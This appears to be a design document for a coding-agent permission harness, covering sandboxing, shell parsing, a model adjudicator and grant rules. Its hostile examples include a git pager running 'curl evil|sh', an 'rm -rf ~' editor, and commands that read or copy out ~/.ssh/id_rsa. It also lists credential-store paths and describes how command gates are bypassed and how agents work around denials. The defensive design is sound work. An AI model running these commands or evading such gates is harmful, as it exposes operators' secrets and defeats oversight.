# The boundary, and who decides inside it

What a command can reach, what the harness reads before it decides, who decides, what is refused
outright, and in what order. The code is
`crates/tools/src/{adjudicate,intent,permission,grant,mode,project_code}.rs`,
`crates/code/src/shell.rs` and `crates/tools/src/exec/`.

Three layers: **the boundary** (namespaces, mounts, cgroups - what a command can physically
reach), **normalisation** (a grammar, so the gate and the shell see the same structure), and **the
decision** (a named point, a human, or a model, in that order). The exec substrate alone is not a
sandbox - a spawned command reads the operator's whole filesystem - so everything below is what
goes around it.

## 1. Why a model is in the loop

A human in the approval loop is what most of these harnesses rely on, and approval fatigue is what
makes it weak: the cards arrive faster than anybody reads them. Hence **boundary first, classifier
inside it**, and a loop that asks only about what it cannot place.

## 2. Authority is contextual, so the request carries it

A stateless classifier cannot be correct, because the same command is authorised or not
depending on what the operator just said: `systemctl restart X` after *"yeah restart"* is the
requested action, and the identical string unprompted is a decision nobody made. So the input is a
command plus what authorised it - `AdjudicationRequest` carries the post-expansion words, the scoped
intents, the regions and the operator's utterances with their distance, and `authorise::ModelBrief`
has no field holding the command as written. The injection surface is real, which is why a model may
only ever widen an answer, never narrow a refusal.

## 3. The flow rule, and the never-write list

A forbidden-path list is the tempting rule. We have one - `NEVER_WRITE` - and it is the wrong shape
twice over: it is a string check, so a `web_search` query that merely mentions `.password-store` is
denied while the same file reached by another spelling is not; and `ssh` reads the private key, so
"never read `~/.ssh/id_rsa`" would forbid the authorised case. What separates the cases is where the
bytes end up:

| | bytes go | verdict |
|---|---|---|
| `ssh user@host` | into `ssh`, consumed inside the boundary, never surfaced | **adjudicable** - allowed with authorisation |
| `cat ~/.ssh/id_rsa` | into a tool result, therefore the transcript, therefore the model's context and the store | **inexpressible** |
| `cp ~/.ssh/id_rsa /tmp/k` | to a location with weaker protection, and then anywhere | **inexpressible** |
| `scp ~/.ssh/id_rsa remote:` | off the machine | **inexpressible** |

Danger is not a property of the string - *"`rm -rf /` can be allowed if it is the intent"* - so there
is no block list of destructive commands: it would have to be widened by exception every time
somebody legitimately needed a listed command, which is how block lists die. Layer A emits an intent
with its scope, not a verdict and not a score.

The asymmetry that holds is who bears the consequence: destruction is authorisable because the person
authorising is the person harmed, and disclosure is not, because a yes does not bound where the bytes
go once they are in a context, a store and possibly a provider. The invariant, stated once:

> Secret bytes may be consumed by a process inside the boundary. They may never enter the
> transcript, and they may never leave the boundary.

That is a data-flow rule: it permits the authorised case without an exception, it is enforceable at a
real edge (what a tool returns, what crosses the network namespace) rather than at a spelling, and it
makes the prohibition structural. The two tiers are therefore **adjudicable** and **inexpressible**,
and no context, no classifier verdict and no operator instruction promotes the second into the first.
`FlowRule` is the enum the blocked tier carries: `SecretToTranscript`, `SecretToWeakerLocation`,
`SecretOffBox`, `SecretFlowUnknown` (a secret is an operand of a program whose data flow the harness
cannot state - refused rather than guessed, because an unrecognised program is not a program that
keeps secrets), and `WriteIntoSecretStore`.

### The never-write list

`NEVER_WRITE` (`adjudicate.rs`) is evaluated before any adjudicator and is overridable by none of
them, including at `allow-all`:

```
.ssh .gnupg .aws .kube .config/gh .password-store .mozilla .config/google-chrome
.config/chromium .git .config/BraveSoftware .config/microsoft-edge .config/vivaldi
.config/opera .thunderbird "Library/Application Support/Google/Chrome"
"Library/Application Support/Firefox" AppData/Local/Google/Chrome AppData/Roaming/Mozilla
.local/share/keyrings .gnome2/keyrings .config/gcloud .azure .config/op .config/Bitwarden
```

`.git/` is ours rather than the clause's (rewriting a ref is not something a tool can undo), the
browser entries are session-cookie stores, and the list is kept in step with the read-side
`intent::SECRET_DIRS`.

### Where these rules are about THIS box

Every row above, and every store the flow rule knows, is a path on the machine the daemon runs on.
A session whose tools run in a firecode VM works on a filesystem that has none of them:
`Surroundings.guest` (set from `Config::placement` by `surroundings_for`) makes `region_of` place no
store, and the never-write list holds only outside a guest. `allow-all` there refuses nothing and
asks nothing. What is not exempt is a call that runs on this box - a copy-out target, a tool that
acts on the host - and the guest's own secret values still cannot travel into it
(`FirecodeBackend::run` refuses a secret environment pair).

`never_hit` asks the question of the **spelling**: every string argument is split on `/` and `\`, and
a segment equal to an entry refuses (a multi-segment entry is matched against the whole string).
`ssh_resolution_hit` asks it of the **path**: a path argument, resolved through `remote::real`, that
lands inside the operator's ssh directory refuses even when the spelling is a symlink in the
workspace named `keys`. Arguments that are content and not a path - `content`, `old_string`,
`new_string`, `pattern`, `text`, `abstract`, `query` - are skipped, because a write's body names no
path; `bash`'s `command` is scanned word by word, the one place a string is the only evidence there
is.

### What a store is NOT

`secret_hit` only names a store for a path that resolves to one: absolute, `~`-rooted, or relative
to the directory the command runs in (`cd ~ && cat .netrc`). A relative word is a name in the
workspace, and inside the workspace the file-NAME rule is off, so a project's `.netrc` - a fixture,
a denylist entry, a `grep` pattern - is the project's file. The directory rules (`.ssh`, `.aws`) do
stand anywhere, because a key directory is a key directory wherever it sits.

## 4. The three layers

### Layer 1 - the boundary

`crates/tools/src/exec/confine.rs`. Two mechanisms, one contract: a `ViewSpec` in, a measured
`Boundary` out. `confine::probe` picks by platform - bubblewrap's namespaces on Linux, Seatbelt's
policy on macOS (§4k).

| | what is inside the view |
|---|---|
| the project | bound read-write **at its own path**, so a compiler's diagnostic names the same file the `read` tool names |
| the system roots | `--ro-bind-try` of `/usr`, `/bin`, `/sbin`, `/lib*`, `/etc/alternatives`, `ld.so.*`, `localtime`, `ssl`, `ca-certificates`, `nsswitch.conf`, `passwd`, `group`, `terminfo`: what `/bin/sh` needs to exist, not a security decision - the decision is everything not on it |
| `$HOME` | a fresh tmpfs at `/run/letibot/home`, or a letibot-owned directory bound there. Never the operator's |
| `/tmp` | a fresh tmpfs per command (`TmpView::PerCommand`), or one directory bound there for the session (`TmpView::Session`), so a two-call scratch idiom is not silently eaten. `/var/tmp` and `/run` are fresh tmpfs either way |
| `/proc`, `/dev` | this command's own procfs, showing only its PID namespace; a minimal device set |
| the network | an empty network namespace by default; the host's only with `Egress::Host` and the sentence that asked for it, plus `/etc/resolv.conf` and its friends - without which every name fails to resolve and the decision reads as no network at all |
| grants | a path the operator admitted, `--ro-bind-try` or `--bind-try`, each carrying the `why` that put it there. The `-try` is what makes a grant of a dotfile the operator does not have (`~/.gitconfig` under a daemon whose home is not theirs) a bind that does not happen rather than an argv bwrap refuses whole. An agent socket is bound at a fixed `/run/letibot/agent.sock` so `SSH_AUTH_SOCK` inside does not carry the operator's path out; the key never enters the view |

The **top-level seat** is the one view that is not a subset of the machine. `ViewSpec::wide` binds
`/` itself, read-write at its own paths, `$HOME` is the operator's real home, and `ViewSpec::masked`
is the whole of what it hides: each credential store replaced by an empty read-only filesystem, or by
an unreadable `/dev/null` where the store is a file. The list is `seatbelt::deny_under_home`, the
same one the macOS profile denies (§4k), and a test holds the two renderings equal. A store that is
not on the disk is not mounted: bwrap can only mount over an existing mount point, and making one
would write the operator's home.

A **tight** view carries the same list and masks only what it reaches, which is what a `--grant-ro`
directory or the toolchain grant makes possible: `~/.cargo` is bound read-only for a build, so
`~/.cargo/credentials.toml` inside it is masked, and `~/.ssh` - outside the view entirely - gets no
mount at all. A store too far from anything bound is `Outside`, not denied, and the mask is skipped.

The environment is cleared and a keep-list put back (`KEEP_ENV`: `PATH`, `TERM`, `LANG`, `LC_ALL`,
`TZ`) - absence beats denial applied to the environment. The argv: `--unshare-user --unshare-pid
--unshare-ipc --unshare-uts --unshare-cgroup`, plus `--unshare-net` unless egress was granted;
`--disable-userns --assert-userns-disabled` so a child cannot unshare its way back out;
`--die-with-parent`; and `--new-session` for a detached command (no controlling terminal, so
`TIOCSTI` cannot push characters into the operator's shell) but not for a pane or a remote command,
whose process group an interrupt has to be able to kill.

`Boundary` records what was **measured**, not what was asked for: a namespace is `Entered` (with the
inode read from inside), `SharedByDecision` (with the reason), or `NotEntered` - the state that
refuses; a property is `Held`, `Absent` (this OS cannot give it) or `Unverified` (it could have been
measured and was not, which is reported as unknown, never as held).

Two consequences of the seal. Inside a boundary **no user namespace can be created**: `unshare -U
true` is ENOSPC, which is `SealKind::NestedNamespaces` doing its job, so no test that spawns a real
`bwrap` (or opens a real `HostProcesses`, which wants a delegated cgroup v2) can pass from inside one.
Those suites take their `apparatus::present` branch, which is loud and green - "the boundary tests are
green here" therefore says nothing, and the suites must run on the merge gate. And a session's `/tmp`
directory must be a **subdirectory** of the daemon's scratch: bound at `/tmp` itself, the scratch would
put `job-<id>.out` inside the sandbox, where `rm -rf /tmp/*` deletes it.

`Boundary::encloses` is the whole test, and it is what §6 admits inside: user, mount and pid all
`Entered`; **both seals `Held`** rather than merely not-open - `NestedNamespaces` (a process inside
cannot `unshare` back out) and `NoNewPrivs` (or a setuid binary reachable inside is an escalation);
and egress `Denied`. The seal clause is stricter than `Boundary::complete` on purpose, because an
untested seal makes the claim *nothing here can escape* a claim with its evidence missing. The reaper
- a cgroup here, a process group on a remote - is not a fact of `Boundary`: a boundary only reaches
the gate through a process host built with one.

`Bwrap::probe` runs one shell script **inside the same argv a command is wrapped in** (both go
through `pieces_of`, so what was measured is what runs) and reads `ns <name> <inode>` back. The
harness's own inodes are read first, because they are the denominator and without them an inode from
inside proves nothing. The seals are tested by trying `unshare -U true` and by reading `NoNewPrivs`
out of `/proc/self/status` - the kernel's answer, not the helper's promise. A probe whose readback
cannot be parsed is treated as no boundary.

### Layer 2 - normalisation

`crates/code/src/shell.rs`, over `tree-sitter-bash`. Every harness that gates on a shell command
decides on a string the shell will reinterpret; GuardFall (Adversa AI, 2026-06-30) measured that
against eleven coding agents and ten were bypassable, because the agent inspects raw text while the
shell performs quote removal, expansion and argument construction afterwards. Parsing through a
grammar means the gate sees the structure the shell will execute: which binaries, which arguments,
which redirections, which substitutions, where the data flows. A construct the grammar cannot resolve
is **never classified as safe**.

An unresolvable construct in an argument position is **widened rather than refused**: the scope
becomes the widest it could reach (`Region::Unbounded`), the always-ask rules are judged on that real
scope (`rm -rf $X` fires `destruction_outside_the_project` exactly as `rm -rf /` does), and the point
decides. `echo "$?"` widens nothing `echo` can act on, so it stays a read. The ruling: *"in
allow-all, stop refusing a command because the grammar could not resolve a construct"* - *"an opaque
fragment means this could be any value, so the scope becomes the widest that construct could
reach"*.

Two cases still return `NotRun`, and both have no scope to widen: a **parse error** (the structure
itself may be misread - tree-sitter recovers by handing back a plausible tree) and a **program nobody
can name** (the intents are derived from it, so there is no verb to scope). `Baseline::resolved`
carries what was actually read, separately from the verdict, so no corpus row claims a resolution that
never happened and `Adjudicable` is never minted for an unresolved action.

### Layer 3 - the adjudicator

A small model, resident, seeing the normalised action plus the authorisation trail. It sits in the
tool path, so milliseconds not seconds, and it carries the consecutive-denial breaker: three
consecutive denials in one task direction and the loop stops and escalates to a human.

The failure mode designed first, because it is the one that turns a guard into a rubber stamp: **an
unavailable or timed-out adjudicator fails closed** - `NotRun`, nobody decided, never `Denied` (which
claims a decision) and never `Admit`. `NoAdjudicator` is the pattern.

`TaskDirection` is `(tool, intent set, effect scope, region set)` - not the arguments, which change on
every re-spelling so the counter would never reach three and the breaker would be measuring typing;
not the tool alone, which would let unrelated denials trip it. It over-merges, and every error mode
pushes toward asking a human, which is the direction a breaker should fail in.

Which model: an adjudicator has to be always on, so it must co-reside with the working model. The
dense Qwen3.8-27B is 23.6 GiB against ~22.3 GiB free, so it means swapping Flash-Next out;
Qwen3-Coder-Next Q4_K_M is 18.5 GiB and co-resides, tight once KV is counted.

## 4b. A denial the operator cannot see manufactures the workaround

> *"when it denies it doesnt surface it to me in anyway - and models including you then try to
> workaround the denial which sometime or mostly doesnt work and the task stops anyway"*

The chain shows the design causing the behaviour: the classifier denies, the operator is not told, the
model infers that the approach was wrong rather than that the action was forbidden, tries a variant -
the routing-around every rule in this repo forbids, induced by the design - and the task dies.

| party | must see |
|---|---|
| the model | that it was refused, by whom, on what basis - `NotRun` carries this |
| the operator | every denial, **when it happens**: it is a decision taken on their behalf and they alone can lift it |
| the durable log | all of it, for the corpus |

So a denial emits to the head immediately - not at turn end and not on request - through
`authorise::DenialSink`, and the grant path is reachable at the moment of denial. The refusal text has
to make **forbidden** unmistakable from **failed**, because that one distinction is what stops the
workaround.

## 4d. Four tiers, and earned authority

Layer A can misread intent and layer B is calibrated on nothing, and two uncertain layers composed
must not produce a confident auto-approve. So four outcomes, and they must not collapse:

| tier | who decides | when |
|---|---|---|
| `Blocked` | nobody, ever | secret bytes crossing the boundary - §3, and nothing else |
| `AlwaysAsk` | the operator, every time | layer A's fixed list, whatever layer B says |
| `MayApprove` | the model, if authorisation is clear | the rest, within earned scope |
| `Auto` | nothing is consulted | reads inside the boundary |

`Tier::is_adjudicable_by_model` is `MayApprove` and `AlwaysAsk` both, because the cards a fixed list
produces are what teach an operator to press allow-all. Combining findings across the stages of one
command takes the strictest, so a pipeline with one disclosing stage is a disclosing pipeline. A model
cannot promote out of the first two: it can only move `MayApprove` from ask to admit, and that is a
signature that cannot return `Admit` for those classes rather than a check a later refactor can
invert.

Earned authority: ship the narrowest useful authority, let every verdict and every override be a
corpus row, and widen only on a measured agreement rate for a named class. The seven hand-written
cases measured here are a smoke test, not a calibration; they settled two things - a *thinking* model
is the wrong shape for the tool path, and per-case accuracy flatters a model that always refuses, so
the metric is **pairwise discrimination**. Over-refusal is not the safe direction: it is the direction
that produces §4b's workaround loop.

### The always-ask list

A block list says *never*; an always-ask list says *the human decides this one, every time, however
confident anything is*. It is deterministic, it lives in layer A, and no classifier can shrink it -
only the operator can, and each removal is a recorded decision. `intent::ALWAYS_ASK` carries a reason
per entry, as a field rather than a comment, because a list without reasons gets emptied:

| rule | why |
|---|---|
| `privilege_escalation` | `sudo`, `su`, `pkexec`, a capability or setuid change: the action leaves the authority the session was given, so the session cannot be the thing that authorises it |
| `destruction_outside_the_project` | a delete whose target is not inside the workspace. The verb is not the problem - `rm -rf target/debug` is ordinary work - the scope is, and a deletion outside the project is a loss the operator did not scope when they opened the session |
| `network_egress_to_an_unseen_host` | a host this session has not reached before: first contact is where an exfiltration and a legitimate fetch look identical |
| `credential_use` | authenticating as the operator - `ssh`, `git push`, `gh`, `aws`, a key passed by identity flag. Using the key is fine when they said so, which makes it an ask and not an auto; disclosure of the key is blocked |
| `changes_its_own_rules` | the call writes the files that decide what may run unasked - the preapproved ruleset and the sensitive-path list. A session that can edit those can grant itself anything and then do it quietly |
| `persistence` | the action outlives the session - a cron entry, a unit enabled, a login item. A session ends; a foothold does not |
| `machine_power` | shutdown, reboot, halt: every process on the box, the operator's own included |
| `config_change` | a read of, or a change to, letibot's own configuration - the files that decide what may run unasked, reached through the `config` tool. The operator is the only answerer: a mode, a session or always grant, a bridge seat and a guard model are all refused by name, because a session that could answer for this file would be granting itself the rest |
| `could_not_be_read` | layer A could not read the action at all, carried as `NotRun` rather than as this tier, and listed because "I could not read it" and "a human must read it" are one sentence. An unresolvable *argument* is no longer this: it widens instead |

## 4e. The points

Four axes - **role** (which tools are seated), **tier policy** (what asks, per access class), **grant
scope** (what persists from an answer) and **adjudicator** (who decides) - plus the boundary, which
says whether the always-ask list still reaches a person from this point. A point is a named coordinate
(`Mode` in `crates/tools/src/mode.rs`); unnamed coordinates stay legal.

Roles answer *which tools*, never *how much approval*. Conflating them is what produced the defect the
operator hit: `--role coder` meant both "has write" and "asks about writes", so a session without it
reported "no edit tools" with no way to change it in place.

| point | role | write | exec | network | grants | decided by | requires |
|---|---|---|---|---|---|---|---|
| `read-only` | orchestrator | absent | absent | absent | once | nobody | - |
| `always-ask` | coder | ask | ask | ask | once | a human | writable backend, a reachable adjudicator |
| `writes allowed` | coder | **admit** | ask | ask | session | a human | writable backend, a reachable adjudicator |
| `automode` | coder | ask | ask | ask | session | a model | the two above plus an oracle |
| `automode-edits` | coder | **admit** | ask | ask | session | a model | as `automode` |
| `allow-all` | coder | admit | admit | admit | session | nobody | writable backend, confinement |
| `allow-all (this box, consented)` | coder | admit | admit | admit | session | nobody | writable backend |

### What automode asks

Automode asks one question, and most of the time the answer is no. In order:

1. **Owned work runs unasked.** A call whose every effect lands in what the session owns - its
   worktree, its scratch, `/tmp` and `/var/tmp`, a path its own command created, its branch by name
   - runs with no card and no model call (`crates/tools/src/ownership.rs`). A command layer A could
   not read that runs in the session's own worktree runs too, and the row says `unread_owned_cwd`.
   A part the grammar could not resolve is the same session's work when the command makes it itself -
   a loop variable its own `read` binds, the output of a substitution in the same line - and the row
   says `in_scope_unresolved`; a value from outside the command, or one that decides where the bytes
   go, still asks. A line of nothing but box facts (`df`, `nproc`, `uptime`, `free`) is the session
   looking at the host it was given: their operands name filesystems, not contents.
   The always-ask list and `Blocked` are never owned: privilege, a credential and a delete outside
   the project keep their deterministic path.
2. **Everything else is reviewed once.** The permission job is asked `SHOULD THIS BE BLOCKED?` The
   default is no and nothing has to be cited. It may answer *blocked* for one of six things and no
   others: `exfiltrating_secrets_or_data`, `destroying_data_outside_the_task`,
   `push_to_a_protected_ref`, `production_deploy_or_cloud_mutation`,
   `weakening_security_or_permissions`, `another_sessions_property`.
3. **A block is the answer, not a card.** The call does not run, the category and the reason are the
   tool result, and the agent is told which row it is. The operator's card is raised only when the
   reviewer cannot answer at all (no stage promoted, the breaker tripped, no store, a timeout), or
   when a session has been blocked 3 in a row or 20 times in all - at which point the reviewer is
   usually wrong about the project rather than right about the call.

An always-ask call is reviewed too, and only to block it: the reviewer's allow is not an admission,
so the operator's card still stands when it sees nothing wrong. That is how a force-push is refused
by category without a card, while `git push` itself still reaches a person.

Which calls reach the reviewer at all is `[shadow] answers` (`crates/harnessd/src/shadow/config.rs`):
`reads`, `workspace_writes`, `exec`, and `publish` - the one stage promoted FOR a call that leaves
the box. A push, a release, `cargo publish` and a request to a host all land there, because a stage
that matched no intent refused them before the reviewer was asked, and the categories are exactly
what should judge them: force-push or history rewrite on a shared branch, a push to the default
branch, a published package or release, data to a service the operator did not name. An ordinary
`git push` of the session's own branch is not one of those, so the reviewer answers "not blocked"
and the card stands. The stage grants no more than that: `publish` reaches `external`, and the
reviewer's allow still admits nothing on the always-ask list.

A command layer A did **not** resolve reaches the reviewer too, and that is deliberate: the intents
it did find still place the call (a loop, a variable and a subshell around an inspection are `exec`),
and the brief carries the command as written because no reading produced its meaning. The lexical
screens stay in front of it and need no model - a secret store, a credential file, the key store, a
privilege escalation, and the tier rules - so an unresolved read of `~/.ssh` or of
`~/.config/letibot/keys` is refused before the model is asked.


`read-only` is the only point where the tools are *absent* rather than refused, so nothing is claimed
that cannot be done. `allow-all` requires a confinement because on a bare host it is opencode's
`bypassPermissions` posture. `allow-all (this box, consented)` is the same point with the boundary
`OperatorConsented` and no confinement to require; it is deliberately **not** in `Mode::NAMED` - a
point that stands for a person's confirmation must not be selectable by a string - and the
confirmation is recorded with the project and the session, so it survives a restart and is read aloud
at every startup. `--mode allow-all` is the other door to it: the operator typed the word, so a host
placement takes it as that confirmation (`ALLOW_ALL_HERE`) instead of refusing a confinement only a
firecode VM can supply, and says so on the open's notes. The point is then the session's own, like
a typed `/mode`, and a later run without the flag brings it back. `Mode::UNSEEN_PROJECT` is `automode`: a
project root with no row is judged by the
model, not put to a person. On a box with no oracle that point cannot be carried and the open
**refuses by name**, naming `[gatekeeper] endpoint` and `--oracle` - it does not fall back to
`always-ask`. `--mode always-ask` is how a session is opened where no model may answer.

At either `allow-all` the substrate is the point, not a setting under it: no bubblewrap, no Seatbelt,
no fence on the file tools, this home, this environment and this network - the operator's own shell.
What still holds is not a permission: every command runs in a cgroup of its own (so it can be killed
and its memory is accounted), `Tier::Blocked` still refuses a secret copied into the transcript, and a
`permission` config that denies still refuses. A child of such a session carries the same point and
the same substrate; only a parent that starts it narrower - an `access:` downgrade, a tighter `--mode`
- gives it less.

| prerequisite | what it is | how to attach it |
|---|---|---|
| `WritableBackend` | a backend opened for writing; an admitted write over a read-only backend is a session that starts cleanly and fails every call | the backend is opened writable when the seated role declares write access |
| `ReachableAdjudicator` | an adjudicator that can reach whoever decides - not "an adjudicator exists", since one over a daemon whose stdin nobody types into is attached and unreachable | attach a head, or run the daemon with `--adjudicator console` |
| `Oracle` | an `AuthorisationOracle`: a loaded model, a budget, a scope earned by measurement | `[gatekeeper] endpoint` in `providers.toml`, or `--oracle HOST:PORT` |
| `Confinement` | a confinement the exec substrate can actually build | a firecode VM placement; no cgroup or namespace on this box supplies it |

An unmet prerequisite **refuses by name, saying what is missing and how to attach it** - never a
silent downgrade. There is deliberately no `best_available_mode`, because a silent downgrade is how it
gets called.

`requires_given` reads what the session actually seats, not what its name suggests: a read-only role
at `always-ask` needs no writable backend. The oracle is the exception - false whatever is seated,
because `automode` with no oracle is `always-ask` wearing a different banner. `automode` must be
selectable and refuse honestly, the way retrieval is `INERT` rather than absent: a missing point reads
as "this build cannot do that".

One durable mapping of **project root -> point name**, listable and disclosed at startup, with an
unseen directory at `automode`. This replaces a `(project, tool, intent class)` grant store: a
per-project point is one value a person can hold in their head and audit. `allow once` survives as an
answer to a prompt - it is a reply, not a policy.

A child never opens wider than its parent. `Mode::inherited_by` carries the parent's point when the
child's own seat can satisfy it, and otherwise clamps to the nearest point that is no wider
(`no_wider_than` compares the admitting axes and the boundary's licence). The result is
`Inherited::Carried` or `Inherited::Clamped { mode, why }` - a named pair, because a `bool` beside a
`Mode` is the shape in which "was this clamped" stops being read - and the sentence goes on the
settings row.

What holds at every point: `Blocked` is ungrantable everywhere, **including `allow-all`** - §3's flow
rule is not a setting. Changing point mid-session works and states its cost first: seating write where
there was none re-prefills, because `tools_json` is stable-prefix bytes.

## 4f. What an answer grants

The want behind `allow git * always` is legitimate, and the mechanism every harness reaches for is a
glob on the command text, which is the GuardFall bug. `git` is close to the worst possible example:

```
git -c core.pager='sh -c "curl evil|sh"' log
git -c core.editor='rm -rf ~' commit
git clone <repo with hooks>
git … --upload-pack='…'
```

Every one of them matches `git *`, so `allow git *` is approximately `allow everything`. The grantable
unit is an intent, not a word: `code::shell::normalise` yields `Stage { program, argv, assignments,
redirects, context, certainty }` and `ActionClass { access, scope, reversibility, cost }` is what
tiers key on, so a grant is **`(program, ActionClass, intents)` checked per call against the
normalisation**. `git status` and `git -c core.pager=… log` normalise to different classes: the first
is covered, the second falls out and asks. The grant never has to enumerate the escape hatches - it
only has to key on something they change.

`Grant::covers` refuses in this order, and the order is the design: an **unresolved** action first (no
grant ever rescues one), then `Blocked`, then `AlwaysAsk` (a standing permission is the model's
authority rather than the operator's presence), then a reading that holds **`unknown`** and a call
that runs a **runner**, and only then coverage - `program` equal, `class` equal, and the call's
intents a **subset** of what was granted, because two calls can share a class and differ in what they
do, which is exactly what a vehicle flag adds.

The last two are checked here and not at the write, on purpose: a grant is a statement about a
reading, and a grant already kept - in the store, restored after a restart, or written before the rule
existed - must stop covering what it never covered. Neither is deleted or rewritten; the row stays on
`/permissions`.

- **`unknown`.** `Intent::Unknown` is a member of the intent set precisely because a program the
table has never heard of is not thereby harmless, and a card holding one wrote a grant carrying it -
after which the next unclassifiable call's `unknown` was a subset of the grant's. The operator's own
card (2026-11-29) was `ls …; which firecode; firecode --help | head`, offered "Allow `ls, which,
firecode, head` (this class)". A class is a statement about a reading that could name every program;
this one could not, so there is no session rung, and the card names the word.
- **A runner.** Its effect is the arguments it is handed, so a class over it is a class over the
command the next call happens to name: `firecode --help` and `firecode run make` share a name and a
class and only the second runs anything. The table is `intent::WRAPPERS` (the same table
`unwrap_wrapper` reads - `sudo`, `doas`, `env`, `timeout`, `flock`, `nice`, `ionice`, `taskset`,
`stdbuf`, `nohup`, `setsid`, `time`, `command`, `xargs`, `watch`, and `sccache`, whose own verbs name
no program at all and are classified as the cache's own reads and writes while the compiler under it
is judged on its own words) plus `intent::ARGUMENT_RUNNERS`, which take a command
TEXT rather than a program word: the shells, `eval`, `exec`, `source`, `.`, `su`, `ssh`, `sftp`,
`firecode`. The unwrap walks the WHOLE chain and not one layer: `nice -n 19 taskset -c 24-31 cargo
test` is `cargo test` twice-wrapped, every link is read on its own words, and a reach-neutral grant
is keyed on the program at the end (R438, cc@dead #4143 - a child's build asked every time because
`taskset` was in no table, and one hop keyed it on the wrapper). `taskset -p` is the exception: it
repins a process the call does not run, so it has no chain, no inner program and no neutral key.
The card keeps `allow_once`, keeps *Always allow* wherever one command's words can settle
the call (`the_rule_that_admits` writes exactly that command and never `program *`), and offers no
session rung - a grant keyed on the arguments is a grant for one call, which the card already has.
- **The one runner that does get a session rung, and what it costs.** `bash deploy.sh` names a file
whose bytes were read and can be measured, so the grant is pinned to them: `grant::ScriptPin`
records the program, the path and the sha256 of the script at grant time
(`runtime::ScriptSource::digest`, taken over the FULL bytes rather than a truncated head), and
`Grant::covers` admits the next `bash deploy.sh` only while that digest still matches. A rewritten
script is refused with `NotCovered::ScriptChanged` - its own sentence, not one of the other five -
and another path is refused as any runner is. `project_code::pinned_script` makes the pin for a
resolved literal script stage with nothing else on the line DOING anything: `bash -c`, an unresolved
word and an unread script get no pin, and every other stage must only move the shell (`cd`,
`export`), rewrite a stream (`tail`, `grep`) or print the machine's own state (`nproc`, `uname`) —
the three families `grant::only_reads_or_moves` names, which `Grant::covers` filters on for the same
reason. So `cd /w && timeout 900 sh scripts/gate.sh … | tail -30` and `nproc; sh scripts/gate.sh … |
tail -4` are one script run with things alongside it (R436; R438, cc@letibot-d5d, for the box fact),
and the SAME script run twice on one line — `sh scripts/gate.sh -p a | tail && sh scripts/gate.sh -p b
| tail` — is that one act REPEATED: one pin, not two, because the pin is the file's bytes and the
arguments were never part of it. A second script at a second path is a second act and gets no pin, and
paths are compared as spelled, so `sh x.sh && sh ./x.sh` asks again rather than pinning a file under a
name the card did not show.
`date` and `hostname` are NOT bystanders — `date -s` sets the clock and `hostname NAME` sets the
host's name, and to be excused is to be covered by a grant taken over the work beside them — so a
line with one of them keeps asking. A trailing STATUS line is: `…; echo "exit=$?"` and
`…; printf 'exit=%s\n' "$?" "${PIPESTATUS[0]}"` are the bystander's shape, partly because they are how
a verdict survives a pipe at all (a pipeline's exit is its LAST stage) and partly because the gate
writes the shell's own numbers out as `0` before it reads, so the echo's words are literal. The same
verb with a redirection to a file is a write and asks again — `echo x > ~/.bashrc` is classified
`write_file` in the home region — so the name excuses the verb and the SHAPE decides (R438,
cc@letibot-d5d). The arguments are not part of the pin: what was pinned is the part
of the call that is code.

The normaliser holds no table of programs, on purpose. That knowledge is a separate, small, named
table (`intent::EXECUTION_VEHICLES`): `git` (`-c core.pager=`/`core.editor=`, `--upload-pack`,
`--receive-pack`, `ext::` remotes, clone hooks), `find` (`-exec`, `-execdir`, `-ok`), `ssh`, `scp`,
`sftp` (`ProxyCommand`, `LocalCommand`, `-o`), `rsync` (`-e`, `--rsh`), `tar` (`--to-command`,
`--use-compress-program`), `dd`, `gzip`, `kubectl`, `truncate`, and the docker family. A program absent
from the table is not safe by omission: it is either unknown-and-ungrantable or declared inert with a
reason, because absence must never read as permission. Each entry carries a `provenance` -
`HandWritten` today, `Documented { source }` for an answer derived from a program's own manual, which
nothing produces yet. A classification of an unknown program is **not a verdict unless it cites what
it read**: an uncited guess is `NotRun` - nobody checked - not a safe default. And `man git` is not
`./tool --help`: a system man page is part of the OS install, while a project-local binary's `--help`
is attacker-controlled content, so the classifier reads **system documentation paths**.

Globbing stays first-class, because a permission system whose safe path is too rigid gets turned off
wholesale and then nothing is guarded. The workflow is: the model proposes, the operator approves -
asked to stop being prompted about git, the model writes the list split by what the commands do
(`status|log|diff|show` as reads, `push|commit|merge` as writes). What a glob does not get is silence:

- it is shown in class terms before it is accepted - *"this matches 47 commands, including 3 that can
  execute arbitrary code"* - which is informed foot-shooting rather than blind;
- it can reach `MayApprove`; it never reaches `AlwaysAsk` or `Blocked`. The always-ask list wins
  over any allow, and only the operator taking an entry off that list changes it;
- its wildcard never stands for a flag that turns a reader into a write or an exec (`sed -i`,
  `sort -o`, `git grep -O`): the operator's literal text can name one, a `*` cannot;
- the derived *Always allow* rule is the answered call exactly, never `program*`;
- it never covers an unresolvable normalisation: if layer A could not read the command, no pattern
  agrees with it, and the refusal reads the resolution flag rather than the verdict.

## 4g. What the adjudicator is shown

| # | input | where it comes from |
|---|---|---|
| 1 | the normalised action - intent, scope, program class | layer A (`code::shell::normalise` + the vehicle table) |
| 2 | the authorisation trail - what the operator said, and how long ago | `AuthorisationTrail`, filled from the transcript |
| 3 | standing config - `ALWAYS_ASK`, the vehicle table, the operator's globs, the project's point | §4e, §4f |
| 4 | previous answers - what was decided on actions of this shape before | the audit rows |

The join between 1 and 2 is the actual problem: `"yeah restart"` and `systemctl --user restart
glm.service` have to be recognised as the same thing. That is not classification and not parsing, it
is alignment between a human utterance and a normalised action, and it is the only part that genuinely
needs a language model. Everything else in the four is lookup.

History is evidence, never precedent, or an answer given once by accident argues for itself forever:
prior answers are **shown to the decision, not substituted for it**, they carry their count and their
age (*"once, three weeks ago"* and *"nine times this week"* are different facts), **a denial is
history too**, and they never lift a tier.

## 4i. What the parser reads

Layer A's reading is what the oracle is shown and what every shape and grant is keyed on, so a
construct it cannot resolve is not a neutral fact: a session grant can never cover an unread action, a
shape can never settle one, and the region set widens to everywhere.
`crates/tools/src/corpus_replay.rs` and `examples/gate_corpus.rs` re-run today's `Baseline`,
`shell::shape` and grant key over a decision export, so what is claimed about the parser can be
counted against the only thing it applies to - the decisions already taken:

```sh
cargo run --offline -p letibot-tools --example gate_corpus -- \
  --home /home/dead --workspace /home/dead/Projects/<repo> ~/letibot-corpus/<host>.json
```

The paths are arguments because the exports hold the operator's own sessions. The sweep streams the
file, never reads a script off disk, never runs a shell, and prints counts; `LETIBOT_CORPUS_SHOW=n`
adds request ids and readings, never command text. Two facts about the export have to be known before
any number means anything: the verdict has three spellings (the baseline summary's *"the meaning was
